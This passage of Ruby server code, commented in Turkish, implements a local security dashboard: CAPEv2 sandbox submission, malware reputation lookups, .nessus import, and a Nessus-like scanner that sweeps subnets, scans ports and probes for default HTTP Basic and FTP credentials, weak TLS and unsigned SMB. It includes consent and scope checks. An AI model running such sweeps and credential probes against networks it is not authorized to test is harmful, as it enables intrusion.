        queried_at: Time.now.utc.iso8601,
        note: 'Yerel IOC beslemesi ve hashler için MalwareBazaar query=get_info kullanıldı. Eşleşme yoksa confidence: unknown; bu temiz hüküm değildir.'
      }
      record_evidence('malware', payload, target: '127.0.0.1', status: 'completed',
                      source: 'api/malware/query', note: 'Malware/IOC itibar sorgusu')
      payload.to_json
    rescue StandardError => e
      { status: 'error', reason: e.class.to_s, error: e.message.to_s[0, 200],
        confidence: 'unknown', never_clean: true, simulated: false }.to_json
    end

    get '/api/malware/reputation' do
      content_type :json
      rows = STATE_MUTEX.synchronize { Array(STATE[:malware_reputations]).last(50).dup }
      { status: 'ok', count: rows.length, results: rows, never_clean: true, simulated: false }.to_json
    end

    # ==========================================
    # CAPEv2 DİNAMİK MALWARE ANALİZİ
    # İzole CAPE sunucusuna örnek gönderimi; CAPE_URL yoksa fail-closed.
    # Açık onay (consent+authorized) + AuthzScope yerel kapsam kapısı zorunlu.
    # ==========================================
    get '/api/cape/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::CapeClient)
        return { status: 'unavailable', reason: 'cape_client_unavailable', configured: false,
                 simulated: false }.to_json
      end
      persisted = NetworkAnalyzer::CapeClient.list_persisted(limit: 20)
      NetworkAnalyzer::CapeClient.status.merge(persisted_count: persisted.length,
                                               recent_persisted: persisted.first(10)).to_json
    end

    get '/api/cape/tasks' do
      content_type :json
      active = STATE_MUTEX.synchronize do
        Array(STATE[:cape_tasks].values).last(30).map do |t|
          t.reject { |k, _| k == :result || k == :report }
        end
      end
      persisted = defined?(NetworkAnalyzer::CapeClient) ?
        NetworkAnalyzer::CapeClient.list_persisted(limit: 50) : []
      { status: 'ok', active: active, tasks: persisted, count: persisted.length,
        simulated: false }.to_json
    end

    get '/api/cape/tasks/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      live = STATE_MUTEX.synchronize { STATE[:cape_tasks][id] }
      return live.to_json if live
      persisted = defined?(NetworkAnalyzer::CapeClient) ?
        NetworkAnalyzer::CapeClient.load_persisted(id) : nil
      persisted ? persisted.to_json : { status: 'error', reason: 'task_not_found', task_id: id }.to_json
    end

    post '/api/cape/submit' do
      content_type :json
      unless defined?(NetworkAnalyzer::CapeClient)
        return { status: 'unavailable', reason: 'cape_client_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      path = body['path'].to_s.strip
      if path.empty?
        return { status: 'error', reason: 'path_required', error: 'path_required', simulated: false }.to_json
      end
      if defined?(NetworkAnalyzer::AuthzScope)
        allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?('127.0.0.1', 'scan')
        unless allowed
          return { status: 'denied', error: 'target_out_of_scope', target: '127.0.0.1',
                   detail: scope_info, simulated: false }.to_json
        end
      end
      unless NetworkAnalyzer::CapeClient.configured?
        return { status: 'unavailable', reason: 'cape_not_configured', configured: false,
                 simulated: false, note: 'CAPE_URL / NETANALYZER_CAPE_URL tanımlı değil.' }.to_json
      end
      expanded = File.expand_path(path)
      unless File.file?(expanded)
        return { status: 'error', reason: 'file_not_found', path: path, simulated: false }.to_json
      end
      if defined?(NetworkAnalyzer::AuthzScope)
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'cape_dynamic_analysis', target: '127.0.0.1',
          result: { path: expanded, sample_name: File.basename(expanded) }
        )
      end
      task_id = SecureRandom.hex(8)
      initial = {
        task_id: task_id, status: 'running', stage: 'cape_submit',
        path: expanded, sample_name: File.basename(expanded),
        started_at: Time.now.utc.iso8601, simulated: false, cancel: false,
        consent_recorded: true
      }
      STATE_MUTEX.synchronize do
        STATE[:cape_tasks] ||= {}
        STATE[:cape_tasks][task_id] = initial
        if STATE[:cape_tasks].length > 60
          STATE[:cape_tasks].keys.first(STATE[:cape_tasks].length - 60).each { |old| STATE[:cape_tasks].delete(old) }
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('cape_progress', { task_id: task_id, stage: 'cape_submit' })
      Thread.new do
        result = nil
        begin
          result = NetworkAnalyzer::CapeClient.analyze_file(
            path: expanded,
            timeout: body['timeout'],
            poll_interval: body['poll_interval'],
            max_wait: body['max_wait'],
            query_ioc: body.key?('query_ioc') ? !!body['query_ioc'] : true,
            cancelled: -> { STATE_MUTEX.synchronize { STATE[:cape_tasks][task_id]&.[](:cancel) == true } }
          )
          result[:internal_task_id] = task_id
          result[:task_id] ||= task_id
          result[:status] = 'cancelled' if result[:reason] == 'cape_poll_cancelled'
          if result[:status] == 'completed' && defined?(NetworkAnalyzer::EvidenceStore) &&
             NetworkAnalyzer::EvidenceStore.recordable_result?(result)
            record_evidence('malware', result, target: result[:sample_sha256].to_s,
                            status: 'completed', source: 'cape_dynamic',
                            note: 'CAPEv2 dinamik analiz raporu (gerçek sandbox çıktısı).')
          end
        rescue StandardError => e
          result = { task_id: task_id, status: 'error', reason: 'cape_worker_error',
                     error: e.message.to_s[0, 200], simulated: false }
        ensure
          result ||= { task_id: task_id, status: 'error', reason: 'cape_no_result', simulated: false }
          result[:finished_at] = Time.now.utc.iso8601
          STATE_MUTEX.synchronize do
            STATE[:cape_tasks][task_id] = result.merge(internal_task_id: task_id, cancel: false)
            if result[:cape_task_id] && result[:cape_task_id] != task_id
              STATE[:cape_tasks][result[:cape_task_id]] = STATE[:cape_tasks][task_id]
            end
          end
          if result[:status] == 'cancelled'
            NetworkAnalyzer::DashboardServer.broadcast('cape_cancelled', result)
          else
            NetworkAnalyzer::DashboardServer.broadcast('cape_complete', result)
          end
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started', consent_recorded: true, simulated: false }.to_json
    rescue StandardError => e
      { status: 'error', reason: e.class.to_s, error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200),
        simulated: false }.to_json
    end

    post '/api/cape/cancel/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      ok = STATE_MUTEX.synchronize do
        task = STATE[:cape_tasks][id]
        if task && task[:status] == 'running'
          task[:cancel] = true
          task[:status] = 'cancelling'
          true
        else
          false
        end
      end
      { task_id: id, status: ok ? 'cancelling' : 'not_running' }.to_json
    end

    # ==========================================
    # NESSUS-LIKE — YEREL ORKESTRATÖR (API / BINARY YOK)
    # Nessus çağrılmaz; mevcut gerçek motorlar sırayla çalıştırılır.
    # ==========================================

    def self.nessus_emit(task_id, event, data)
      broadcast(event, data.merge(task_id: task_id))
    end

    def self.nessus_step(task_id, results, stage, status, detail)
      step = { stage: stage, status: status, detail: detail.to_s[0, 300], at: Time.now.iso8601 }
      results[:steps] << step
      nessus_emit(task_id, 'nessus_step', step)
      step
    end

    def self.wait_for_nested_nmap(task_id, nested_id, timeout_seconds)
      deadline = Time.now.to_f + timeout_seconds
      loop do
        if scan_cancelled?(task_id)
          cancel_nmap_scan(nested_id)
          return { status: 'cancelled' }
        end
        nested = STATE_MUTEX.synchronize { STATE[:nmap_results][nested_id] }
        return nested if nested && %w[completed error cancelled].include?(nested[:status].to_s)
        return { status: 'error', error: 'nmap_timeout' } if Time.now.to_f > deadline
        sleep 0.2
      end
    end

    def self.nessus_discover(task_id, results, target, ports, timeout)
      tool_status = NetworkAnalyzer::ToolIntegration.status['nmap'] || {}
      nmap_available = tool_status['available'] == true || tool_status[:available] == true

      if nmap_available
        nested_id = nmap_scan(target, {
          scan_type: 'syn', ports: ports, os_detect: true, service_scan: true,
          script_scan: false, security_audit: false, traceroute: false,
          host_discovery: true, timeout: timeout
        })
        STATE_MUTEX.synchronize do
          entry = STATE[:active_scans][task_id]
          entry[:nested_nmap_id] = nested_id if entry
        end
        nested = wait_for_nested_nmap(task_id, nested_id, timeout + 10)
        if nested[:status] == 'cancelled'
          results[:status] = 'cancelled'
          return nil
        end
        if nested[:status] == 'completed'
          return {
            source: 'real_nmap_binary',
            open_ports: Array(nested[:open_ports]).map do |p|
              { port: p[:port].to_i, service: p[:service].to_s,
                version: p[:version].to_s, state: p[:state].to_s }
            end,
            hosts: Array(nested[:hosts]), os: nested[:os_guess]
          }
        end
        results[:nmap_error] = nested[:error] || nested[:reason] || 'nmap_failed'
      end

      open = port_scan(target, ports, task_id)
      {
        source: 'builtin_tcp_connect',
        open_ports: open,
        hosts: [target],
        os: nil,
        note: if results[:nmap_error]
                "Nmap başarısız (#{results[:nmap_error]}); gerçek TCP connect kullanıldı"
              else
                'Nmap kurulu değil; gerçek TCP connect kullanıldı'
              end
      }
    end

    def self.nessus_credentialed_step(task_id, results, target, options = {})
      unless defined?(NetworkAnalyzer::CredentialedAudit)
        return {
          source: 'credentialed_patch_audit', status: 'error',
          reason: 'credentialed_engine_unavailable', findings: [], simulated: false
        }
      end

      profile = options[:profile].to_s
      profile = 'auto' if profile.empty?
      nessus_step(task_id, results, 'credentialed', 'running',
                  "#{profile} profiliyle gerçek SSH envanteri")

      result = NetworkAnalyzer::CredentialedAudit.run(
        target,
        profile: profile,
        task_id: task_id,
        progress: lambda do |pct, detail|
          nessus_emit(task_id, 'nessus_progress', {
            progress: pct, stage: 'credentialed', detail: detail
          })
          nessus_step(task_id, results, 'credentialed', 'progress',
                      "#{detail} (#{pct}%)")
        end
      )

      nessus_step(task_id, results, 'credentialed', result[:status].to_s,
                  "#{Array(result[:checks]).length} kontrol / #{Array(result[:findings]).length} gerçek bulgu")
      result.merge(source: 'credentialed_patch_audit', simulated: false)
    rescue => e
      {
        source: 'credentialed_patch_audit', status: 'error', reason: e.class.to_s,
        error: e.message.to_s[0, 200], findings: [], simulated: false
      }
    end

    # Yerel ağa bağlı cihazları gerçekten keşfeder ve her birini ayrı ayrı tarar.
    # Modem değil, modeme bağlı cihazlar odaktır. 192/172/10/169.254 fark etmez.
    def self.nessus_sweep_step(task_id, results, target, options = {})
      ports = options[:ports].to_s.strip
      ports = '22,80,443,445,3389,8080,8443' if ports.empty?

      networks = if target.to_s.include?('/')
        [target.to_s.strip]
      else
        begin
          addr = IPAddr.new(target.to_s.strip)
          NetworkAnalyzer::AuthzScope.local_networks.select do |cidr|
            IPAddr.new(cidr).include?(addr)
          end
        rescue
          []
        end
      end

      if networks.empty?
        return {
          source: 'local_network_sweep', status: 'skipped', reason: 'no_local_network',
          networks: [], hosts: [], findings: [], simulated: false,
          note: 'Hedef bu makinenin bağlı olduğu yerel ağlardan biri değil; kapsam dışı cihaz taranmaz.'
        }
      end

      nessus_step(task_id, results, 'sweep', 'running',
                  "Yerel ağ keşfi: #{networks.join(', ')}")

      subnets = networks.flat_map do |cidr|
        net = IPAddr.new(cidr)
        if net.prefix <= 24
          count = [1 << (24 - net.prefix), 8].min
          Array.new(count) do |i|
            IPAddr.new(net.to_i + (i * 256), Socket::AF_INET).to_s + '/24'
          end
        else
          [cidr]
        end
      end.uniq

      truncated = networks.any? { |c| IPAddr.new(c).prefix < 24 && (1 << (24 - IPAddr.new(c).prefix)) > 8 }

      hosts = []
      subnets.each_with_index do |subnet, index|
        break if scan_cancelled?(task_id)
        net = IPAddr.new(subnet)
        probe_ip = IPAddr.new(net.to_i + 1, Socket::AF_INET).to_s
        nessus_emit(task_id, 'nessus_progress', {
          progress: 5 + (((index + 1) * 40) / [subnets.length, 1].max),
          stage: 'sweep', detail: "#{subnet} ARP/ICMP keşfi"
        })
        devices = scan_network_devices({ ip: probe_ip })
        hosts.concat(devices.map { |d| d[:ip].to_s })
      end

      hosts = hosts.reject(&:empty?).uniq
      nessus_step(task_id, results, 'sweep', 'start',
                  "#{hosts.length} gerçek cihaz keşfedildi")

      findings = []
      host_results = []
      hosts.each_with_index do |host, index|
        break if scan_cancelled?(task_id)

        nessus_emit(task_id, 'nessus_progress', {
          progress: 50 + (((index + 1) * 45) / [hosts.length, 1].max),
          stage: 'sweep', detail: "#{host} port taraması"
        })
        nessus_step(task_id, results, 'sweep', 'check',
                    "#{host}: gerçek TCP port taraması (#{index + 1}/#{hosts.length})")

        open = port_scan(host, ports, task_id)
        entry = { host: host, open_ports: open, source: 'builtin_tcp_connect' }
        unless open.empty?
          vuln = nessus_vulnerability_step(task_id, results, host, open)
          entry[:vulnerability] = vuln
          Array(vuln[:findings]).each do |finding|
            findings << finding.merge(target: host, target_ip: host)
          end
        end
        host_results << entry
      end

      status = scan_cancelled?(task_id) ? 'cancelled' : 'completed'
      nessus_step(task_id, results, 'sweep', status,
                  "#{host_results.length} cihaz tarandı / #{findings.length} gerçek bulgu")

      {
        source: 'local_network_sweep', status: status,
        target: target, networks: networks, subnets: subnets,
        hosts: host_results, host_count: hosts.length,
        findings: findings, simulated: false,
        note: truncated ? 'Geniş ağ ilk 8 /24 bloğuyla sınırlı; daha dar CIDR verin.' : nil
      }
    rescue => e
      {
        source: 'local_network_sweep', status: 'error', error: e.message.to_s[0, 200],
        networks: networks || [], hosts: [], findings: [], simulated: false
      }
    end

    def self.nessus_vulnerability_step(task_id, results, target, open_ports)
      ports = Array(open_ports).map { |p| p[:port].to_i }.reject(&:zero?).uniq
      # Keşif fazında açık port bulunamadıysa zafiyet taraması yapma.
      # Aksi halde VulnScanner kendi varsayılan port listesine düşer ve
      # kullanıcının seçtiği port kapsamıyla uyumsuz bulgu üretir.
      if ports.empty?
        return {
          source: 'VulnScanner', status: 'skipped', reason: 'no_open_ports',
          cve_source: 'not_evaluated', summary: {}, findings: [],
          note: 'Keşif fazında açık port yok; bu kapsamda zafiyet bulgusu üretilmedi.'
        }
      end
      vuln = scan_vulnerabilities(target, ports, task_id)
      {
        source: 'VulnScanner',
        status: vuln[:status].to_s,
        cve_source: vuln[:cve_source] || 'unavailable_no_feed',
        cve_warning_code: vuln[:cve_warning_code],
        cve_warning: vuln[:cve_warning],
        summary: vuln[:summary] || {},
        findings: Array(vuln[:findings]).first(200)
      }
    end

    def self.local_compliance_target?(target)
      value = target.to_s.strip.downcase
      return true if %w[127.0.0.1 ::1 localhost].include?(value)
      Socket.ip_address_list.any? { |addr| addr.ip_address.to_s.downcase == value }
    rescue
      false
    end

    def self.nessus_compliance_step(task_id, results, target, options = {})
      unless local_compliance_target?(target)
        return {
          source: 'local_compliance_audit', status: 'skipped',
          reason: 'remote_credentialed_not_implemented', simulated: false,
          findings: [], note: 'Policy Compliance yalnızca yerel hedeflerde çalışır.'
        }
      end

      profile = options[:profile].to_s.strip
      profile = 'auto' if profile.empty? ||
                          !NetworkAnalyzer::ComplianceAudit::PROFILES.any? { |p| p[:id] == profile }
      nessus_step(task_id, results, 'compliance', 'running', "#{profile} yerel politika denetimi")

      on_progress = lambda do |p|
        nessus_step(task_id, results, 'compliance', p[:stage] || 'check',
                    "#{p[:detail]} (#{p[:progress]}%)")
        nessus_emit(task_id, 'nessus_progress', p.merge(stage: 'compliance'))
      end

      final = NetworkAnalyzer::ComplianceAudit.run(
        target: target,
        profile: profile,
        task_id: task_id,
        cancelled: lambda { scan_cancelled?(task_id) },
        on_progress: on_progress
      )

      findings = Array(final[:checks]).select { |c| c[:status] == 'fail' }.map do |c|
        {
          id: "compliance_#{c[:id]}", target: target, target_ip: target,
          port: nil, service: 'local', title: c[:title], severity: c[:severity],
          category: c[:category], source: 'local_compliance_audit',
          verification: c[:verification], verified: c[:verification] == 'real_os_command',
          evidence: c[:evidence], description: c[:detail],
          remediation: 'İlgili yerel ayarı kurumsal politika gereği gözden geçirin.',
          command: c[:command], exit_code: c[:exit_code]
        }
      end

      status = scan_cancelled?(task_id) ? 'cancelled' : final[:status].to_s
      nessus_step(task_id, results, 'compliance', status,
                  "#{findings.length} gerçek politika bulgusu / #{Array(final[:checks]).length} kontrol")
      final.merge(
        status: status, findings: findings, verified_only: true,
        source: 'local_compliance_audit', simulated: false
      )
    end

    WEB_APP_COMMON_PORTS = [80, 443, 8080, 8443, 9443].freeze

    def self.parse_web_app_ports(value, default = '80,443')
      str = value.to_s.strip.empty? ? default.to_s : value.to_s
      ports = []
      str.split(/[,\s]+/).each do |token|
        if token =~ /\A(\d+)-(\d+)\z/
          from = $1.to_i
          to = $2.to_i
          next if from < 1 || to > 65_535 || from > to
          # Kısa aralıklar gerçekten taranabilir; geniş aralıklarda yalnızca
          # bilinen web portlarını seçilir, "1-1000" gibi bir girdi port 1'e
          # dönüşüp yanıltıcı bir sonda üretmesin.
          candidates = (to - from) <= 64 ? (from..to).to_a : WEB_APP_COMMON_PORTS.select { |p| p.between?(from, to) }
          ports.concat(candidates)
        elsif token =~ /\A\d+\z/
          port = token.to_i
          ports << port if port.between?(1, 65_535)
        end
      end
      ports.uniq.first(12)
    end

    def self.nessus_web_app_step(task_id, results, target, ports_value, timeout)
      ports = parse_web_app_ports(ports_value, '80,443')
      if ports.empty?
        return {
          source: 'deep_probes', status: 'skipped', reason: 'no_valid_ports',
          probes: [], findings: [], note: 'Geçerli HTTP/TLS portu seçilmedi.'
        }
      end

      probe_timeout = [[timeout.to_i / 30, 2].max, 4].min
      findings = []
      probes = []
      evidence_json = lambda do |value|
        JSON.generate(value) rescue safe_text(value.inspect, 1200)
      end
      add_finding = lambda do |id, port, service, title, severity, evidence|
        findings << {
          id: id, target: target, target_ip: target, port: port, service: service,
          title: title, severity: severity, source: 'deep_probe',
          verification: 'real_probe_response', verified: true,
          evidence: evidence_json.call(evidence),
          description: 'Gerçek protokol yanıtından doğrulandı.',
          remediation: 'İlgili servis yapılandırmasını gözden geçirin.'
        }
      end
      web_ports = [80, 443, 8080, 8443, 9443]
      nessus_step(task_id, results, 'web_app', 'running', "#{ports.length} portunda gerçek derin sondalar")
      ports.each_with_index do |port, idx|
        break if scan_cancelled?(task_id)
        ssl = [443, 8443, 9443].include?(port)
        service = case port
                  when 21 then 'ftp'
                  when 22 then 'ssh'
                  when 445 then 'smb'
                  when 80, 8080 then 'http'
                  when 443, 8443, 9443 then 'https'
                  else "http-#{port}"
                  end
        nessus_emit(task_id, 'nessus_progress', {
          progress: 10 + ((idx + 1).to_f / ports.length * 80).round,
          stage: 'web_app', detail: "#{target}:#{port} derin sondalar"
        })
        entry = { port: port, service: service, ssl: ssl }

        if web_ports.include?(port)
          methods = NetworkAnalyzer::DeepProbes.http_methods(target, port, ssl: ssl, timeout: probe_timeout)
          entry[:http_methods] = methods
          reflected = methods[:evidence] && methods[:evidence][:trace_reflected]
          trace_listed = Array(methods[:methods]).map { |m| m.to_s.upcase }.include?('TRACE')
          if methods[:verified] && (reflected || trace_listed)
            add_finding.call("http_trace_#{port}", port, service, 'HTTP TRACE yansıtılıyor', 'medium',
                             methods[:evidence])
          end

          basic = NetworkAnalyzer::DeepProbes.http_basic_defaults(target, port, ssl: ssl, timeout: probe_timeout)
          entry[:http_basic_defaults] = basic
          if basic[:verified] && Array(basic[:hits]).any?
            add_finding.call("http_basic_default_#{port}", port, service,
                             'Varsayılan HTTP Basic kimlik bilgisi kabul edildi', 'critical',
                             { attempts: basic[:attempts], hits: basic[:hits] })
          end

          if ssl
            tls = NetworkAnalyzer::DeepProbes.tls_enum(target, port, timeout: probe_timeout)
            entry[:tls_enum] = tls
            legacy = (tls[:protocols] || {}).select do |name, v|
              v[:supported] && name.to_s.match?(/TLSv1\.[01]/)
            end
            if legacy.any?
              add_finding.call("legacy_tls_#{port}", port, service, 'Eski TLS protokolü destekleniyor', 'low',
                               legacy)
            end
          end
        elsif port == 21
          ftp = NetworkAnalyzer::DeepProbes.ftp_defaults(target, 21, timeout: probe_timeout)
          entry[:ftp_defaults] = ftp
          if Array(ftp[:hits]).any?
            add_finding.call("ftp_default_#{port}", port, 'ftp', 'Varsayılan FTP kimlik bilgisi kabul edildi', 'high',
                             { hits: ftp[:hits] })
          end
        elsif port == 445
          smb = NetworkAnalyzer::DeepProbes.smb_signing(target, 445, timeout: probe_timeout)
          entry[:smb_signing] = smb
          if smb[:verified] && smb[:signing_required] == false
            add_finding.call("smb_signing_#{port}", port, 'smb', 'SMB signing zorunlu değil', 'high',
                             { signing_enabled: smb[:signing_enabled], signing_required: smb[:signing_required], dialect: smb[:dialect] })
          end
        else
          entry[:note] = 'Bu port Web App Test kapsamında HTTP/TLS portu değil; HTTP sondası çalıştırılmadı.'
        end

        probes << entry
      end

      status = scan_cancelled?(task_id) ? 'cancelled' : 'completed'
      nessus_step(task_id, results, 'web_app', status,
                  "#{findings.length} gerçek derin-probe bulgusu / #{probes.length} port")
      {
        source: 'deep_probes', status: status, ports: ports, probes: probes,
        findings: findings.first(200), verified_only: true,
        note: 'Her bulgu gerçek ağ yanıtından üretilir; kanıt yoksa bulgu yok.'
      }
    end

    def self.nessus_scan(target, options = {})
      task_id = SecureRandom.hex(8)
      template_id = options[:template].to_s
      template = NetworkAnalyzer::NessusLike.template(template_id) || NetworkAnalyzer::NessusLike.template('basic_network')
      results = {
        task_id: task_id, target: target,
        template: template[:id], template_name: template[:name],
        status: 'running', started_at: Time.now.iso8601,
        steps: [], findings: [], discovery: nil, vulnerability: nil,
        simulated: false, source: 'local_nessus_like_orchestrator'
      }

      STATE_MUTEX.synchronize do
        STATE[:nessus_tasks][task_id] = results
        STATE[:active_scans][task_id] = {
          status: 'running', tool: 'nessus', target: target,
          template: template[:id], started: Time.now.to_f
        }
      end
      nessus_emit(task_id, 'nessus_progress', { progress: 3, stage: 'queued' })

      Thread.new do
        begin
          ports = options[:ports].to_s.strip.empty? ? template[:default_ports].to_s : options[:ports].to_s.strip
          timeout = [[options[:timeout].to_i, 30].max, 600].min

          if scan_cancelled?(task_id)
            results[:status] = 'cancelled'
          elsif Array(template[:engines]).include?('credentialed')
            results[:credentialed] = nessus_credentialed_step(
              task_id, results, target, profile: options[:profile], timeout: timeout
            )
            results[:findings] = Array(results[:credentialed][:findings])
            results[:status] = if results[:credentialed][:status] == 'error'
                                 'error'
                               else
                                 scan_cancelled?(task_id) ? 'cancelled' : 'completed'
                               end
          elsif Array(template[:engines]).include?('sweep')
            results[:sweep] = nessus_sweep_step(
              task_id, results, target, ports: ports, timeout: timeout
            )
            results[:findings] = Array(results[:sweep][:findings])
            results[:status] = scan_cancelled?(task_id) ? 'cancelled' : 'completed'
          elsif Array(template[:engines]).include?('compliance')
            results[:compliance] = nessus_compliance_step(
              task_id, results, target, profile: options[:profile]
            )
            results[:findings] = Array(results[:compliance][:findings])
            results[:status] = scan_cancelled?(task_id) ? 'cancelled' : 'completed'
          elsif Array(template[:engines]).include?('deep')
            results[:web_app] = nessus_web_app_step(task_id, results, target, ports, timeout)
            results[:findings] = Array(results[:web_app][:findings])
            results[:status] = scan_cancelled?(task_id) ? 'cancelled' : 'completed'
          else
            nessus_step(task_id, results, 'discovery', 'running', target)
            discovery = nessus_discover(task_id, results, target, ports, timeout)
            unless discovery.nil?
              results[:discovery] = discovery
              nessus_step(task_id, results, 'discovery', 'completed',
                          "#{Array(discovery[:open_ports]).length} açık port / kaynak: #{discovery[:source]}")
              nessus_emit(task_id, 'nessus_progress', { progress: 55, stage: 'discovery' })

              if Array(template[:engines]).include?('vulnerability') && !scan_cancelled?(task_id)
                nessus_step(task_id, results, 'vulnerability', 'running', 'VulnScanner')
                results[:vulnerability] = nessus_vulnerability_step(task_id, results, target, discovery[:open_ports])
                results[:findings] = Array(results[:vulnerability][:findings])
                nessus_step(task_id, results, 'vulnerability', 'completed',
                            "#{results[:findings].length} gerçek bulgu")
              end
              results[:status] = scan_cancelled?(task_id) ? 'cancelled' : 'completed'
            end
          end

          results[:end_time] = Time.now.iso8601
          STATE_MUTEX.synchronize { STATE[:nessus_tasks][task_id] = results }
          if results[:status] == 'completed' && defined?(NetworkAnalyzer::EvidenceStore)
            STATE_MUTEX.synchronize do
              NetworkAnalyzer::EvidenceStore.record(
                STATE, section: 'nessus', target: target, status: 'completed',
                source: 'nessus/scan', data: results
              )
            end
          end
          if results[:status] == 'cancelled'
            nessus_emit(task_id, 'nessus_cancelled', results)
          else
            nessus_emit(task_id, 'nessus_complete', results)
          end
        rescue => e
          results[:status] = 'error'
          results[:error] = safe_text(e.message, 200)
          results[:end_time] = Time.now.iso8601
          STATE_MUTEX.synchronize { STATE[:nessus_tasks][task_id] = results }
          nessus_emit(task_id, 'nessus_error', results)
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          nessus_emit(task_id, 'task_done', {})
        end
      end

      task_id
    end

    def self.cancel_nessus_scan(task_id)
      nested = nil
      ok = STATE_MUTEX.synchronize do
        entry = STATE[:active_scans][task_id]
        nested = entry[:nested_nmap_id] if entry
        if entry
          entry[:cancel] = true
          entry[:status] = 'cancelled'
        end
        if STATE[:nessus_tasks][task_id]
          STATE[:nessus_tasks][task_id][:status] = 'cancelled'
          true
        else
          false
        end
      end
      cancel_nmap_scan(nested) if nested
      broadcast('nessus_cancelled', { task_id: task_id, status: 'cancelled' }) if ok
      ok
    end

    get '/api/nessus/status' do
      content_type :json
      NetworkAnalyzer::NessusLike.status.to_json
    end

    get '/api/nessus/templates' do
      content_type :json
      { templates: NetworkAnalyzer::NessusLike.templates }.to_json
    end

    post '/api/nessus/scan' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target specified' }.to_json if target.empty?

      template_id = body['template'].to_s
      template = NetworkAnalyzer::NessusLike.template(template_id)
      return { error: 'template_not_found' }.to_json unless template
      return { error: 'template_not_implemented', reason: template[:reason] || 'not_ready' }.to_json unless template[:runnable] == true

      compliance_template = Array(template[:engines]).include?('compliance')
      credentialed_template = Array(template[:engines]).include?('credentialed')
      action = if compliance_template
                 'compliance'
               elsif credentialed_template
                 'credentialed'
               else
                 'vuln'
               end
      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, action)
      unless allowed
        return { error: 'target_out_of_scope', target: target, detail: scope_info }.to_json
      end

      if compliance_template && !NetworkAnalyzer::DashboardServer.local_compliance_target?(target)
        return {
          error: 'remote_credentialed_not_implemented', target: target,
          detail: 'Policy Compliance yalnızca yerel hedeflerde çalışır. Uzak credentialed denetim için kimlik bilgisi kasası gerekir.',
          simulated: false
        }.to_json
      end

      task_id = NetworkAnalyzer::DashboardServer.nessus_scan(
        target,
        template: template_id,
        ports: body['ports'],
        profile: body['profile'],
        timeout: body['timeout'] || 180
      )
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'nessus_scan', target: target, task_id: task_id,
        result: { template: template_id, source: 'local_orchestrator' }
      )
      { task_id: task_id, status: 'started', target: target, template: template_id }.to_json
    end

    get '/api/nessus/status/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { STATE[:nessus_tasks][params[:task_id]] }
      task ? task.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    get '/api/nessus/results/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { STATE[:nessus_tasks][params[:task_id]] }
      task ? task.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    post '/api/nessus/cancel/:task_id' do
      content_type :json
      id = params[:task_id]
      ok = NetworkAnalyzer::DashboardServer.cancel_nessus_scan(id)
      { task_id: id, status: ok ? 'cancelled' : 'not_running' }.to_json
    end

    # .nessus XML dosyasından içe aktarma (yerel ayrıştırma; Nessus API'si yok)
    post '/api/nessus/import' do
      content_type :json
      raw = request.body.read.to_s
      body = begin
        JSON.parse(raw)
      rescue
        nil
      end
      xml = if body.is_a?(Hash)
              body['xml'].to_s
            elsif request.media_type.to_s.include?('xml') || raw.lstrip.start_with?('<')
              raw
            else
              ''
            end
      source_name = body.is_a?(Hash) ? body['name'].to_s : params[:name].to_s
      if xml.strip.empty?
        return { ok: false, reason: 'xml_required', detail: 'JSON {"xml":"..."} veya application/xml gövdesi gönderin.' }.to_json
      end
      if xml.bytesize > NetworkAnalyzer::NessusImport::MAX_BYTES
        return { ok: false, reason: 'document_too_large', limit: NetworkAnalyzer::NessusImport::MAX_BYTES }.to_json
      end

      parsed = NetworkAnalyzer::NessusImport.parse(xml, source_name: source_name)
      unless parsed[:ok]
        return parsed.to_json
      end

      import_id = SecureRandom.hex(8)
      evidence = NetworkAnalyzer::NessusImport.evidence_data(parsed)
      task = parsed.merge(
        import_id: import_id,
        target: evidence[:target],
        status: 'imported',
        imported_at: Time.now.iso8601,
        xml_sha256: parsed[:sha256]
      )
      STATE_MUTEX.synchronize do
        STATE[:nessus_imports] ||= {}
        STATE[:nessus_imports][import_id] = task
        if defined?(NetworkAnalyzer::EvidenceStore)
          NetworkAnalyzer::EvidenceStore.record(
            STATE, section: 'nessus',
            target: evidence[:target], status: 'imported',
            source: 'nessus_file_import', data: evidence,
            note: "Nessus dosyası içe aktarıldı (#{parsed[:findings].length} bulgu); canlı doğrulama yapılmadı."
          )
        end
      end

      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'nessus_import', target: evidence[:target], task_id: import_id,
        result: { hosts: parsed[:hosts].length, findings: parsed[:findings].length,
                  sha256: parsed[:sha256], encrypted: false }
      ) rescue nil

      {
        ok: true, import_id: import_id, status: 'imported',
        format: parsed[:format], report_name: parsed[:report_name],
        counts: parsed[:counts], hosts: parsed[:hosts],
        findings_preview: parsed[:findings].first(50),
        open_ports: parsed[:open_ports].first(200),
        truncated: parsed[:truncated],
        sha256: parsed[:sha256], simulated: false
      }.to_json
    end

    get '/api/nessus/imports' do
      content_type :json
      list = STATE_MUTEX.synchronize do
        (STATE[:nessus_imports] || {}).values.map do |t|
          {
            import_id: t[:import_id], report_name: t[:report_name],
            source_name: t[:source_name], imported_at: t[:imported_at],
            status: t[:status], counts: t[:counts], sha256: t[:sha256]
          }
        end
      end
      { ok: true, imports: list.reverse, simulated: false }.to_json
    end

    get '/api/nessus/import/:import_id' do
      content_type :json
      task = STATE_MUTEX.synchronize do
        (STATE[:nessus_imports] || {})[params[:import_id]]
      end
      task ? task.to_json : { ok: false, reason: 'import_not_found' }.to_json
    end

    # ==========================================
    # SHANNON AI PENTESTER (harici CLI sarmalayıcısı)
    # ==========================================

